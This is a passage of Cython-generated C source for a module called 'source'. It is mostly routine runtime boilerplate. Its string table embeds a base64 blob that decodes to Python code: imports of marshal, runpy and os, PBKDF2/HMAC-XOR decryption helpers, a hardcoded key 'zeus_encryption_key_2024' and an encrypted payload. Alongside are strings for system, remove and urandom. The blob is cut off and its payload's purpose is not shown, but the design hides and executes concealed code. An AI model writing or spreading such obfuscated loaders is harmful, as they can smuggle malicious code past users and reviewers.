nargs, kwargs)\n#endif\n#define __Pyx_BUILD_ASSERT_EXPR(cond)\\\n    (sizeof(char [1 - 2*!(cond)]) - 1)\n#ifndef Py_MEMBER_SIZE\n#define Py_MEMBER_SIZE(type, member) sizeof(((type *)0)->member)\n#endif\n#if CYTHON_FAST_PYCALL\n  static size_t __pyx_pyframe_localsplus_offset = 0;\n  #include \"frameobject.h\"\n#if PY_VERSION_HEX >= 0x030b00a6\n  #ifndef Py_BUILD_CORE\n    #define Py_BUILD_CORE 1\n  #endif\n  #include \"internal/pycore_frame.h\"\n#endif\n  #define __Pxy_PyFrame_Initialize_Offsets()\\\n    ((void)__Pyx_BUILD_ASSERT_EXPR(sizeof(PyFrameObject) == offsetof(PyFrameObject, f_localsplus) + Py_MEMBER_SIZE(PyFrameObject, f_localsplus)),\\\n     (void)(__pyx_pyframe_localsplus_offset = ((size_t)PyFrame_Type.tp_basicsize) - Py_MEMBER_SIZE(PyFrameObject, f_localsplus)))\n  #define __Pyx_PyFrame_GetLocalsplus(frame)\\\n    (assert(__pyx_pyframe_localsplus_offset), (PyObject **)(((char *)(frame)) + __pyx_pyframe_localsplus_offset))\n#endif // CYTHON_FAST_PYCALL\n#endif\n\n/* PyObjectCall.proto */\n#if CYTHON_COMPILING_IN_CPYTHON\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_Call(PyObject *func, PyObject *arg, PyObject *kw);\n#else\n#define __Pyx_PyObject_Call(func, arg, kw) PyObject_Call(func, arg, kw)\n#endif\n\n/* PyObjectCallMethO.proto */\n#if CYTHON_COMPILING_IN_CPYTHON\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_CallMethO(PyObject *func, PyObject *arg);\n#endif\n\n/* PyObjectCallOneArg.proto */\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_CallOneArg(PyObject *func, PyObject *arg);\n\n/* FetchCommonType.proto */\nstatic PyTypeObject* __Pyx_FetchCommonType(PyTypeObject* type);\n\n/* CythonFunctionShared.proto */\n#define __Pyx_CyFunction_USED 1\n#define __Pyx_CYFUNCTION_STATICMETHOD  0x01\n#define __Pyx_CYFUNCTION_CLASSMETHOD   0x02\n#define __Pyx_CYFUNCTION_CCLASS        0x04\n#define __Pyx_CyFunct""ion_GetClosure(f)\\\n    (((__pyx_CyFunctionObject *) (f))->func_closure)\n#define __Pyx_CyFunction_GetClassObj(f)\\\n    (((__pyx_CyFunctionObject *) (f))->func_classobj)\n#define __Pyx_CyFunction_Defaults(type, f)\\\n    ((type *)(((__pyx_CyFunctionObject *) (f))->defaults))\n#define __Pyx_CyFunction_SetDefaultsGetter(f, g)\\\n    ((__pyx_CyFunctionObject *) (f))->defaults_getter = (g)\ntypedef struct {\n    PyCFunctionObject func;\n#if PY_VERSION_HEX < 0x030500A0\n    PyObject *func_weakreflist;\n#endif\n    PyObject *func_dict;\n    PyObject *func_name;\n    PyObject *func_qualname;\n    PyObject *func_doc;\n    PyObject *func_globals;\n    PyObject *func_code;\n    PyObject *func_closure;\n    PyObject *func_classobj;\n    void *defaults;\n    int defaults_pyobjects;\n    size_t defaults_size;  // used by FusedFunction for copying defaults\n    int flags;\n    PyObject *defaults_tuple;\n    PyObject *defaults_kwdict;\n    PyObject *(*defaults_getter)(PyObject *);\n    PyObject *func_annotations;\n} __pyx_CyFunctionObject;\nstatic PyTypeObject *__pyx_CyFunctionType = 0;\n#define __Pyx_CyFunction_Check(obj)  (__Pyx_TypeCheck(obj, __pyx_CyFunctionType))\nstatic PyObject *__Pyx_CyFunction_Init(__pyx_CyFunctionObject* op, PyMethodDef *ml,\n                                      int flags, PyObject* qualname,\n                                      PyObject *self,\n                                      PyObject *module, PyObject *globals,\n                                      PyObject* code);\nstatic CYTHON_INLINE void *__Pyx_CyFunction_InitDefaults(PyObject *m,\n                                                         size_t size,\n                                                         int pyobjects);\nstatic CYTHON_INLINE void __Pyx_CyFunction_SetDefaultsTuple(PyObject *m,\n                                                            PyObject *tuple);\nstatic CYTHON_INLINE void __Pyx_CyFunction_SetDefaultsKwDict(PyObject *m,\n                                       ""                      PyObject *dict);\nstatic CYTHON_INLINE void __Pyx_CyFunction_SetAnnotationsDict(PyObject *m,\n                                                              PyObject *dict);\nstatic int __pyx_CyFunction_init(void);\n\n/* CythonFunction.proto */\nstatic PyObject *__Pyx_CyFunction_New(PyMethodDef *ml,\n                                      int flags, PyObject* qualname,\n                                      PyObject *closure,\n                                      PyObject *module, PyObject *globals,\n                                      PyObject* code);\n\n/* PyObjectCallNoArg.proto */\n#if CYTHON_COMPILING_IN_CPYTHON\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_CallNoArg(PyObject *func);\n#else\n#define __Pyx_PyObject_CallNoArg(func) __Pyx_PyObject_Call(func, __pyx_empty_tuple, NULL)\n#endif\n\n/* PyDictVersioning.proto */\n#if CYTHON_USE_DICT_VERSIONS && CYTHON_USE_TYPE_SLOTS\n#define __PYX_DICT_VERSION_INIT  ((PY_UINT64_T) -1)\n#define __PYX_GET_DICT_VERSION(dict)  (((PyDictObject*)(dict))->ma_version_tag)\n#define __PYX_UPDATE_DICT_CACHE(dict, value, cache_var, version_var)\\\n    (version_var) = __PYX_GET_DICT_VERSION(dict);\\\n    (cache_var) = (value);\n#define __PYX_PY_DICT_LOOKUP_IF_MODIFIED(VAR, DICT, LOOKUP) {\\\n    static PY_UINT64_T __pyx_dict_version = 0;\\\n    static PyObject *__pyx_dict_cached_value = NULL;\\\n    if (likely(__PYX_GET_DICT_VERSION(DICT) == __pyx_dict_version)) {\\\n        (VAR) = __pyx_dict_cached_value;\\\n    } else {\\\n        (VAR) = __pyx_dict_cached_value = (LOOKUP);\\\n        __pyx_dict_version = __PYX_GET_DICT_VERSION(DICT);\\\n    }\\\n}\nstatic CYTHON_INLINE PY_UINT64_T __Pyx_get_tp_dict_version(PyObject *obj);\nstatic CYTHON_INLINE PY_UINT64_T __Pyx_get_object_dict_version(PyObject *obj);\nstatic CYTHON_INLINE int __Pyx_object_dict_version_matches(PyObject* obj, PY_UINT64_T tp_dict_version, PY_UINT64_T obj_dict_version);\n#else\n#define __PYX_GET_DICT_VERSION(dict)  (0)\n#define __PYX_UPDATE_DI""CT_CACHE(dict, value, cache_var, version_var)\n#define __PYX_PY_DICT_LOOKUP_IF_MODIFIED(VAR, DICT, LOOKUP)  (VAR) = (LOOKUP);\n#endif\n\n/* GetModuleGlobalName.proto */\n#if CYTHON_USE_DICT_VERSIONS\n#define __Pyx_GetModuleGlobalName(var, name)  do {\\\n    static PY_UINT64_T __pyx_dict_version = 0;\\\n    static PyObject *__pyx_dict_cached_value = NULL;\\\n    (var) = (likely(__pyx_dict_version == __PYX_GET_DICT_VERSION(__pyx_d))) ?\\\n        (likely(__pyx_dict_cached_value) ? __Pyx_NewRef(__pyx_dict_cached_value) : __Pyx_GetBuiltinName(name)) :\\\n        __Pyx__GetModuleGlobalName(name, &__pyx_dict_version, &__pyx_dict_cached_value);\\\n} while(0)\n#define __Pyx_GetModuleGlobalNameUncached(var, name)  do {\\\n    PY_UINT64_T __pyx_dict_version;\\\n    PyObject *__pyx_dict_cached_value;\\\n    (var) = __Pyx__GetModuleGlobalName(name, &__pyx_dict_version, &__pyx_dict_cached_value);\\\n} while(0)\nstatic PyObject *__Pyx__GetModuleGlobalName(PyObject *name, PY_UINT64_T *dict_version, PyObject **dict_cached_value);\n#else\n#define __Pyx_GetModuleGlobalName(var, name)  (var) = __Pyx__GetModuleGlobalName(name)\n#define __Pyx_GetModuleGlobalNameUncached(var, name)  (var) = __Pyx__GetModuleGlobalName(name)\nstatic CYTHON_INLINE PyObject *__Pyx__GetModuleGlobalName(PyObject *name);\n#endif\n\n/* PyObjectLookupSpecial.proto */\n#if CYTHON_USE_PYTYPE_LOOKUP && CYTHON_USE_TYPE_SLOTS\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_LookupSpecial(PyObject* obj, PyObject* attr_name) {\n    PyObject *res;\n    PyTypeObject *tp = Py_TYPE(obj);\n#if PY_MAJOR_VERSION < 3\n    if (unlikely(PyInstance_Check(obj)))\n        return __Pyx_PyObject_GetAttrStr(obj, attr_name);\n#endif\n    res = _PyType_Lookup(tp, attr_name);\n    if (likely(res)) {\n        descrgetfunc f = Py_TYPE(res)->tp_descr_get;\n        if (!f) {\n            Py_INCREF(res);\n        } else {\n            res = f(res, obj, (PyObject *)tp);\n        }\n    } else {\n        PyErr_SetObject(PyExc_AttributeError, attr_""name);\n    }\n    return res;\n}\n#else\n#define __Pyx_PyObject_LookupSpecial(o,n) __Pyx_PyObject_GetAttrStr(o,n)\n#endif\n\n/* GetTopmostException.proto */\n#if CYTHON_USE_EXC_INFO_STACK\nstatic _PyErr_StackItem * __Pyx_PyErr_GetTopmostException(PyThreadState *tstate);\n#endif\n\n/* PyThreadStateGet.proto */\n#if CYTHON_FAST_THREAD_STATE\n#define __Pyx_PyThreadState_declare  PyThreadState *__pyx_tstate;\n#define __Pyx_PyThreadState_assign  __pyx_tstate = __Pyx_PyThreadState_Current;\n#define __Pyx_PyErr_Occurred()  __pyx_tstate->curexc_type\n#else\n#define __Pyx_PyThreadState_declare\n#define __Pyx_PyThreadState_assign\n#define __Pyx_PyErr_Occurred()  PyErr_Occurred()\n#endif\n\n/* SaveResetException.proto */\n#if CYTHON_FAST_THREAD_STATE\n#define __Pyx_ExceptionSave(type, value, tb)  __Pyx__ExceptionSave(__pyx_tstate, type, value, tb)\nstatic CYTHON_INLINE void __Pyx__ExceptionSave(PyThreadState *tstate, PyObject **type, PyObject **value, PyObject **tb);\n#define __Pyx_ExceptionReset(type, value, tb)  __Pyx__ExceptionReset(__pyx_tstate, type, value, tb)\nstatic CYTHON_INLINE void __Pyx__ExceptionReset(PyThreadState *tstate, PyObject *type, PyObject *value, PyObject *tb);\n#else\n#define __Pyx_ExceptionSave(type, value, tb)   PyErr_GetExcInfo(type, value, tb)\n#define __Pyx_ExceptionReset(type, value, tb)  PyErr_SetExcInfo(type, value, tb)\n#endif\n\n/* GetException.proto */\n#if CYTHON_FAST_THREAD_STATE\n#define __Pyx_GetException(type, value, tb)  __Pyx__GetException(__pyx_tstate, type, value, tb)\nstatic int __Pyx__GetException(PyThreadState *tstate, PyObject **type, PyObject **value, PyObject **tb);\n#else\nstatic int __Pyx_GetException(PyObject **type, PyObject **value, PyObject **tb);\n#endif\n\n/* PyErrFetchRestore.proto */\n#if CYTHON_FAST_THREAD_STATE\n#define __Pyx_PyErr_Clear() __Pyx_ErrRestore(NULL, NULL, NULL)\n#define __Pyx_ErrRestoreWithState(type, value, tb)  __Pyx_ErrRestoreInState(PyThreadState_GET(), type, value, tb)\n#define __Pyx_ErrFetchWithS""tate(type, value, tb)    __Pyx_ErrFetchInState(PyThreadState_GET(), type, value, tb)\n#define __Pyx_ErrRestore(type, value, tb)  __Pyx_ErrRestoreInState(__pyx_tstate, type, value, tb)\n#define __Pyx_ErrFetch(type, value, tb)    __Pyx_ErrFetchInState(__pyx_tstate, type, value, tb)\nstatic CYTHON_INLINE void __Pyx_ErrRestoreInState(PyThreadState *tstate, PyObject *type, PyObject *value, PyObject *tb);\nstatic CYTHON_INLINE void __Pyx_ErrFetchInState(PyThreadState *tstate, PyObject **type, PyObject **value, PyObject **tb);\n#if CYTHON_COMPILING_IN_CPYTHON\n#define __Pyx_PyErr_SetNone(exc) (Py_INCREF(exc), __Pyx_ErrRestore((exc), NULL, NULL))\n#else\n#define __Pyx_PyErr_SetNone(exc) PyErr_SetNone(exc)\n#endif\n#else\n#define __Pyx_PyErr_Clear() PyErr_Clear()\n#define __Pyx_PyErr_SetNone(exc) PyErr_SetNone(exc)\n#define __Pyx_ErrRestoreWithState(type, value, tb)  PyErr_Restore(type, value, tb)\n#define __Pyx_ErrFetchWithState(type, value, tb)  PyErr_Fetch(type, value, tb)\n#define __Pyx_ErrRestoreInState(tstate, type, value, tb)  PyErr_Restore(type, value, tb)\n#define __Pyx_ErrFetchInState(tstate, type, value, tb)  PyErr_Fetch(type, value, tb)\n#define __Pyx_ErrRestore(type, value, tb)  PyErr_Restore(type, value, tb)\n#define __Pyx_ErrFetch(type, value, tb)  PyErr_Fetch(type, value, tb)\n#endif\n\n/* SliceObject.proto */\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_GetSlice(\n        PyObject* obj, Py_ssize_t cstart, Py_ssize_t cstop,\n        PyObject** py_start, PyObject** py_stop, PyObject** py_slice,\n        int has_cstart, int has_cstop, int wraparound);\n\n/* PyErrExceptionMatches.proto */\n#if CYTHON_FAST_THREAD_STATE\n#define __Pyx_PyErr_ExceptionMatches(err) __Pyx_PyErr_ExceptionMatchesInState(__pyx_tstate, err)\nstatic CYTHON_INLINE int __Pyx_PyErr_ExceptionMatchesInState(PyThreadState* tstate, PyObject* err);\n#else\n#define __Pyx_PyErr_ExceptionMatches(err)  PyErr_ExceptionMatches(err)\n#endif\n\n/* PyObjectSetAttrStr.proto */\n#if CYTHON_USE_TYPE_SLOTS""\n#define __Pyx_PyObject_DelAttrStr(o,n) __Pyx_PyObject_SetAttrStr(o, n, NULL)\nstatic CYTHON_INLINE int __Pyx_PyObject_SetAttrStr(PyObject* obj, PyObject* attr_name, PyObject* value);\n#else\n#define __Pyx_PyObject_DelAttrStr(o,n)   PyObject_DelAttr(o,n)\n#define __Pyx_PyObject_SetAttrStr(o,n,v) PyObject_SetAttr(o,n,v)\n#endif\n\n/* SwapException.proto */\n#if CYTHON_FAST_THREAD_STATE\n#define __Pyx_ExceptionSwap(type, value, tb)  __Pyx__ExceptionSwap(__pyx_tstate, type, value, tb)\nstatic CYTHON_INLINE void __Pyx__ExceptionSwap(PyThreadState *tstate, PyObject **type, PyObject **value, PyObject **tb);\n#else\nstatic CYTHON_INLINE void __Pyx_ExceptionSwap(PyObject **type, PyObject **value, PyObject **tb);\n#endif\n\n/* CLineInTraceback.proto */\n#ifdef CYTHON_CLINE_IN_TRACEBACK\n#define __Pyx_CLineForTraceback(tstate, c_line)  (((CYTHON_CLINE_IN_TRACEBACK)) ? c_line : 0)\n#else\nstatic int __Pyx_CLineForTraceback(PyThreadState *tstate, int c_line);\n#endif\n\n/* CodeObjectCache.proto */\ntypedef struct {\n    PyCodeObject* code_object;\n    int code_line;\n} __Pyx_CodeObjectCacheEntry;\nstruct __Pyx_CodeObjectCache {\n    int count;\n    int max_count;\n    __Pyx_CodeObjectCacheEntry* entries;\n};\nstatic struct __Pyx_CodeObjectCache __pyx_code_cache = {0,0,NULL};\nstatic int __pyx_bisect_code_objects(__Pyx_CodeObjectCacheEntry* entries, int count, int code_line);\nstatic PyCodeObject *__pyx_find_code_object(int code_line);\nstatic void __pyx_insert_code_object(int code_line, PyCodeObject* code_object);\n\n/* AddTraceback.proto */\nstatic void __Pyx_AddTraceback(const char *funcname, int c_line,\n                               int py_line, const char *filename);\n\n/* GCCDiagnostics.proto */\n#if defined(__GNUC__) && (__GNUC__ > 4 || (__GNUC__ == 4 && __GNUC_MINOR__ >= 6))\n#define __Pyx_HAS_GCC_DIAGNOSTIC\n#endif\n\n/* CIntToPy.proto */\nstatic CYTHON_INLINE PyObject* __Pyx_PyInt_From_long(long value);\n\n/* CIntFromPy.proto */\nstatic CYTHON_INLINE long __Pyx_PyIn""t_As_long(PyObject *);\n\n/* CIntFromPy.proto */\nstatic CYTHON_INLINE int __Pyx_PyInt_As_int(PyObject *);\n\n/* FastTypeChecks.proto */\n#if CYTHON_COMPILING_IN_CPYTHON\n#define __Pyx_TypeCheck(obj, type) __Pyx_IsSubtype(Py_TYPE(obj), (PyTypeObject *)type)\nstatic CYTHON_INLINE int __Pyx_IsSubtype(PyTypeObject *a, PyTypeObject *b);\nstatic CYTHON_INLINE int __Pyx_PyErr_GivenExceptionMatches(PyObject *err, PyObject *type);\nstatic CYTHON_INLINE int __Pyx_PyErr_GivenExceptionMatches2(PyObject *err, PyObject *type1, PyObject *type2);\n#else\n#define __Pyx_TypeCheck(obj, type) PyObject_TypeCheck(obj, (PyTypeObject *)type)\n#define __Pyx_PyErr_GivenExceptionMatches(err, type) PyErr_GivenExceptionMatches(err, type)\n#define __Pyx_PyErr_GivenExceptionMatches2(err, type1, type2) (PyErr_GivenExceptionMatches(err, type1) || PyErr_GivenExceptionMatches(err, type2))\n#endif\n#define __Pyx_PyException_Check(obj) __Pyx_TypeCheck(obj, PyExc_Exception)\n\n/* CheckBinaryVersion.proto */\nstatic int __Pyx_check_binary_version(void);\n\n/* InitStrings.proto */\nstatic int __Pyx_InitStrings(__Pyx_StringTabEntry *t);\n\n\n/* Module declarations from 'source' */\n#define __Pyx_MODULE_NAME \"source\"\nextern int __pyx_module_is_main_source;\nint __pyx_module_is_main_source = 0;\n\n/* Implementation of 'source' */\nstatic PyObject *__pyx_builtin_open;\nstatic PyObject *__pyx_builtin_print;\nstatic PyObject *__pyx_builtin_BaseException;\nstatic const char __pyx_k_D[] = \"D\";\nstatic const char __pyx_k_E[] = \"E\";\nstatic const char __pyx_k_AM[] = \"AM\";\nstatic const char __pyx_k_os[] = \"os\";\nstatic const char __pyx_k_pp[] = \"pp\";\nstatic const char __pyx_k_ss[] = \"ss\";\nstatic const char __pyx_k_ase[] = \"ase\";\nstatic const char __pyx_k_sys[] = \"sys\";\nstatic const char __pyx_k_argv[] = \"argv\";\nstatic const char __pyx_k_exit[] = \"__exit__\";\nstatic const char __pyx_k_main[] = \"__main__\";\nstatic const char __pyx_k_name[] = \"__name__\";\nstatic const char __pyx_k_open""[] = \"open\";\nstatic const char __pyx_k_path[] = \"path\";\nstatic const char __pyx_k_read[] = \"read\";\nstatic const char __pyx_k_rndm[] = \"rndm\";\nstatic const char __pyx_k_seek[] = \"seek\";\nstatic const char __pyx_k_test[] = \"__test__\";\nstatic const char __pyx_k_zeus[] = \"zeus\";\nstatic const char __pyx_k_enter[] = \"__enter__\";\nstatic const char __pyx_k_print[] = \"print\";\nstatic const char __pyx_k_write[] = \"write\";\nstatic const char __pyx_k_base64[] = \"base64\";\nstatic const char __pyx_k_exists[] = \"exists\";\nstatic const char __pyx_k_import[] = \"__import__\";\nstatic const char __pyx_k_lambda[] = \"<lambda>\";\nstatic const char __pyx_k_random[] = \"random\";\nstatic const char __pyx_k_remove[] = \"remove\";\nstatic const char __pyx_k_source[] = \"source\";\nstatic const char __pyx_k_system[] = \"system\";\nstatic const char __pyx_k_randint[] = \"randint\";\nstatic const char __pyx_k_urandom[] = \"urandom\";\nstatic const char __pyx_k_b64decode[] = \"b64decode\";\nstatic const char __pyx_k_BaseException[] = \"BaseException\";\nstatic const char __pyx_k_cline_in_traceback[] = \"cline_in_traceback\";\nstatic const char __pyx_k_aW1wb3J0IHRlbXBmaWxlLHpsaWIsbWFy[] = \"aW1wb3J0IHRlbXBmaWxlLHpsaWIsbWFyc2hhbCxiYXNlNjQscnVucHksb3MsaG1hYyxoYXNobGliCmRlZiBfcGJrZGYyKHB3LHNhbHQsaXRzPTEwMDAwMCk6CiAgICByZXR1cm4gaGFzaGxpYi5wYmtkZjJfaG1hYygic2hhMjU2IiwgcHcuZW5jb2RlKCksIHNhbHQsIGl0cywgZGtsZW49MzIpCmRlZiBfa2V5c3RyZWFtKGtleSwgbik6CiAgICBvdXQgPSBiIiIKICAgIGJsayA9IDAKICAgIHdoaWxlIGxlbihvdXQpIDwgbjoKICAgICAgICBjdHIgPSBibGsudG9fYnl0ZXMoOCwgImJpZyIpCiAgICAgICAgb3V0ICs9IGhtYWMubmV3KGtleSwgY3RyLCBoYXNobGliLnNoYTI1NikuZGlnZXN0KCkKICAgICAgICBibGsgKz0gMQogICAgcmV0dXJuIG91dFs6bl0KZGVmIF94b3IoZGF0YSwga2V5KToKICAgIGtzID0gX2tleXN0cmVhbShrZXksIGxlbihkYXRhKSkKICAgIHJldHVybiBieXRlcyhhIF4gYiBmb3IgYSwgYiBpbiB6aXAoZGF0YSwga3MpKQpwdz0iemV1c19lbmNyeXB0aW9uX2tleV8yMDI0IgphPSdVSFwnJSozPEVMPF5cJ0pIY1EzW0VANy8iRkMsUWI+a04wKUo2XyI3XCdpNClcXDsuPyZVSi87KjhpX0VVWVJXZDU2UFQ6bz9sbj5gYFd""CR1tvLC9XKm5yIyJgNjNcXCtDQGYvNyVuWUldRzZmLDtFO2NBP3RnYlUhcFVSTC0zNzAmSj4/bE5Qa3RGXiU3O0pKcVtKWS9cXDRfUj0rJCtAOUIoJHMlLVg8NyxMX0ozLTFmalhrLFFLTGQ8VEA0KlhRWSpfTCw7Oks/TzIsU0hHPWB0PUpEJV0sS1Y0O187bkRYYnQ/b0dOT0QhPyVnQ3JcXHFXSiZkSDU8WkUzMUBCaypoS0Zha0UjaDZXU2NJRTxMTVxcUjtXQFNTNS1NO2xiXSg5JVNHX0w+Xk87UiI+IWJMUGlPU1BVblptISlWODpUYW85cz9eVD9KVGRCLGZtX2NwVTBZbzQjQy1kZy9ZSWZJdWglVXViSVs2Y3BLbVg6QF8wanMkO1wnb1xcVWksW3UkTy5acUM9LSYmbzliVVcrQCtUM1JzIVRBbDViOEBERWNeWFI1dWloR3VOV0BnRVc6JExgXFwrMTlyQGklaVwnX1xcWzgyRWVfYlpERz0hQEVsLFYhc1BwPCFMb2xMYlkkKWU3IyZrbE1Qbz5PP2dAKlhMXS5bI0ZcXD1Ra09yQUE4Pz1LIWxwUT4sN15SQFFpTCotaWptQl50JCgtQl45YUFRLS9WUylmQzo8MUBdYEs0aSg1dChvRmZnXFw2bj1iP25kOzVbQ1BPN1htLkhhOC5TMElnVGExWUcmXWdsJk05TF43UW1wTlFsVWdLcUlMKnNaX0ZpLzhjLFNUOCFsLE0iIWtOUyFnMEk6M3BkQyFTKC0mMT1SLExeZUdtPC9ERkclOVgmW2BAKixQNCFmPHE9WEdMNltacUR1PnVBI2smOWhSRkxvNSMwSlo7YyZKZnFCI29FYmk8QS9STVwnT18iSThfKiZJPjtPYzFNc0A+JXNsWyNiXCdwWENnSVhgXnBhJU5CLWNbYzUuTGg7N3ImZUMqbnQyRTZNISxiJUtGVzFGWCNMLD9OaSJYTVRwMlxcLyRSPC9PTk5DYkcrbXFhMjF1JldAYmU5MEtyNk5cJzxEOFo0Uj1XWGtvMGs7YS9hRlM1Nm1BU0grKjozOEJKZS1VUk9BSyoxUl40QExvSXAhRmBmQSM5QihdRWRXPEdfajBzRFxcXVYyZi8pOTxNcUldRXF1QCJTOkFILylZOkllMWMmTi5ybytlbTIwUV4kaDsjXUlPLDRSIkRXXFxFUFZoK1Zc\"\"XD5KKkhmTj5dXFw9KyxIIztQXFxuXy8jT0ssc2djNWg8ZFFQWCtjOjJwby0xPio7KkljMylRZUY8YDAkLjQxNWM/LyhFWDRcXFpKN047WmlbVEJaVWpNWCYvW1hScEkxMUZwUjM6XCdZOGFBWEdCWHQ/Uzw+bllvJGBPMzxmWGwhPFFCSyMicCZTakRXbDxCKFAuKEU1aF86anIvaUZuI09zKCw5PjBLN3I9ZTxbSEtMM0FFZzJOMDNlLDJKXzdtRkdoUExVLUNuc21ESVhuXiMpZUpTSGVEYClgcGZRK21eN2w5TUUydWciVmwrdTM8ViRTW0h1dXVgO20wa0g+KVdhRUlcJ1BeXzRtaSY4PGY/LktIbkU6VTFMQ0VHTj49MU5oNCRMR3FLWDdOLDdDcyh0YVhGbm0tajZdPytMJV4qP1FLMD1xZ2tBS3NDZFIjQTBPKWFlLFk9M3M0MzlZY1AmL2NIWD0oa3BXLEZEI2MzO2c8RywzPGRSZ2JSMTM/Zko1REpfNTAyQWFsUllmLkFQbzY2VE5IV1ldNEZcJ05dYWZMXzA7TSY9T2ZcXGBXXko6NFRRQENzZzxcJ15gI2lEXVpxcz9aVCpjIWYxQUoudDNHMj9JRm8wJE1Ib2JCX0NvSlVPa24mZjhtU0dda1UqY1BCck45IUdlYyRxUnVEdGssLFRORDdKP1wnOlRNSDAlalkkODhmUlklam0+ZlsmMkE+JEA+NyQoUjo4KlBDNUUxNmpRTzE2IlxcaF1CKTNUYltVVGlNVnI""xK2prc3RYMSlUM2IxXUVhay4ucyZERjxAVWNxOVg7YlkjKDspKS1KTS1fNmZKJCUqWFA3azN1IiFuQGpCT15AQlFFTnNsTFk2TWNOOm08WUpkbFxcanVAcC9PUjQ9JENeYSJsYmotXFxNXFxjI0tKbFtdI1kxRGtAQUlqczcmXFxXR0gyRSlfITIpOCFuV01rOEItMDxZMSkwYFI8L081PCtFYG5gOFRaVUU+JmZ0TV8pWy5Vbz1jKmRLU2BXYVAzcHBuPV1QI3JNbGVbVzJBS0ZMakRuKVJfVW1iK15NVWpJVlwnbEhENCNLKFpuQS5GajgjMkBMV2teQTRSQk1qV01ZI1VfYDhbPWErJlktRi1eKStHQysrZT8lTU5OTEciWixZNC5JOEBAclEsRGROJUElJEtEcz9IbkcqR1lKMj8uRV5tTWg4JEJcJzJzKDoqZUtVWy8tXFxGO1RxJGdGIiFuPU0zMklvXXByV3VhUTBjUUpjLkxRYmclZVVIR0NVVDIsaClVcSFcJyo2a2RDVjliKTZvPy9KTUwlRyxwMjkqQFwnPSZhNCZPZyhdWS0xdFwnXyR1PVBJPnVpSCJIK0BFXFwwWmJCKTdMOklhUW87X2oxT2lAQFwnR0ZTak9hOks6Qi5XZFJmck1eZjFZUT4hUj5pLkpvM2k9ZWpCaWhxXyVBOzY3dWhYOFsqQF9nZWxePCgiOUFQUytCaGZVMCs8YmM6QDw/QWw3WFxcXlRjTDJVTHRYT1hYbF81O0xfRT1eOT0/aClhIXI8JFJYbW9GMmM3JlM6I0diPT0vWiUtMlYsXT5JKGVIYmU5VFIqVkxxcFFIWCtiZkRUUUVaVTAmLTtMLG49VWVpSyE7Ijwjcz5dIjNYaDQ7LTE/PDtWLl9oQTApS15WVyY4OFQ6O1FeKT5oTUZZTzsvPU4+Lz9JPSpxNCpST2hTXFw2JklFP0BaJms1XW1fLj5cXCQ2KkRlNk4kZ1crZHFgXXNWVzdVOjgtYVQ6cSlnTi1UdFZBV2AiPCg7VjcvQSZaOkAoYFo8LCM6ZHQmRXEsXkFtc0ZbTzQ5MzEiaF5oMWFfSXU4YmxqailBNUpOVWZwLygxcSgwUT5YOGYpdC0ockosV15xVT1xJXB1WldaQFwnIjllWFYuTXNLMUpLX3A5SU4hUl9cJzReR1ViXCdtImZWP29ocDc4RktHV2VoWnJoVlc/\"\"WTUuIyY7WyxPYmhoW2JVVW80MFcwMmBwPGlFLSghUHNWLjdzU2RgTWxnW1FNXShiXmcxQD9cXFFrYHBMWi5vSD5iNVFPOENecnFoJWEyYmRUR3IjO0YudDw4WHRdZiUpJi0qI2RdbFg1XCciWEpIa1FyLVciRkZIWFE7aGZDRmUuTkdtZ0ApbnVdZk04MDlmMWdwPG5OMSRoXWZbMFVdcEklKiFJaUQ2KDFMJVQlN2IyXzllRzBLWVtBVTZBMkMiXCdeW3NCJkpRNT82UmtDUDViU2lONnVebVU1KFVxb3E+RysqbDdbMkNoZzNmN1FeZEFfTSEtIWRlNztITjNwV2BQPjUlVl5Ka1RFaTpURUZRaCtMMCE3RmhfdVM9YEtgZyJOP0BeSF9tPVNOSDtJK1orN051biU7bj9lUC1cJzhGXCdAWExdRGIiIigrT1g8aDkza09VRi0iMTNoUU0kRmYqNFNJO1leVVJUai1Va2VzbEtrbnNRU284PllMS3BoXCdIOjZvX29EOUAvPi07dSs5Zj4wMWVJb0FDVS4sWUVWY1xcIS0oQFMvUlAwV3JmOVFMWl9oKz5lSl5JYyFAPWRQOjtmXFxHX09TLk1oOFYsTyQiOTtNXlBFRDlgaFchXXVwNC4tNzRnSCtXY1xcck0qbDo9QF9SIWFmOTFLaWdNXltlLl9JQilVb3MoX1o6VHRyMTlUPU4/bShWaC1iOzBcXGskO1BvQzlFPixjZVwnPDI1aENCQyJBakZCPihcJ1JbOVlMNFY""0MEs7cSVrO0lUYzp1UmUoUUI7VEVSaU48OmxrMVovQm5OOVdCMVk3WD5Bc2VCLS1oZzEtcWFhK3NCJnVxUUIocTdAZDNCZilOPnMzN0tiZyFVXCc/azxxNms0OUpkJCtIbEptWVc8Qm9HRFY7Slo8QG1LZGd1VkJmbmM4RWowWGBFN2k5VT5USS0wKT1HXzcoLiM8UEc4XFwsTSU0UiVrNFpYJC1rQS9rZEcvJCNMRCIjOFdyVGxQODVxXCdCYXRaSUsyJXQuMDMyRygwUk07Z3JJW1RnX2xeSjgpXCdLOldvZWJGbmBqWDsoPzRiNi5dSlJnM145KXBSXFwmWj40Zk0qNSQzYCVpZFFIPDpHRiQqJSFwcDgwZ3AtQEczTWJSWG42M0Y7OWdcJ185SjxcJzNdIWpoNWYiXCdcJ21tQGFYcmIvampQXm1mX0s9RmRhPyxmKWo4JXJlUyFdYzFdT2QqOnA8I3BEPFYvYUsiMT4xYEsoZFdkUSUoSXRJQC1eNHM8c2ZyQF06KmBVQ0o6STBJWFYiSSNjVSpNUV9oYiQ3aE03XFwoZGFUTlNWLUVSZyZsYFQvK1BAPlljWmQ7QEtlTlMiWkRaNitxMjJnUmBFW2A3XCdBTDg5cjQ0LVY0XCdhR14pa20wI0NoSVwnWjE8I1xcIkQoLjpidVVAMipNI2gxMF5WRlFbLnAmL3RmKyR1Z1Q/XCdPazwySHRzWy0mNyVfISNKOlcka2MyYVNTZjx0L1RvPWI+TFFAdEVHNmdzZzVjXFxiYFhPOiUrNlVZIyg+bisyNyI6S0BbWm8pST5yO2hkQCx1TmUvMjhUZE08cmZqcWRQUmcvKWVwWldwKHI5XFxQL1lMMUF1ajstLVBGSC1HQi0hSXBuKWpGM2NPPkhBQGZRYjE3Jkg4RFg9LTtcJy1hI01cXDxaZVotIW0iWjcuOHBcXFJJI2g1TklpRzlmZUdTKkZnR3RqRGNdTlNgWnJDVUEuTD85UGc5YDsv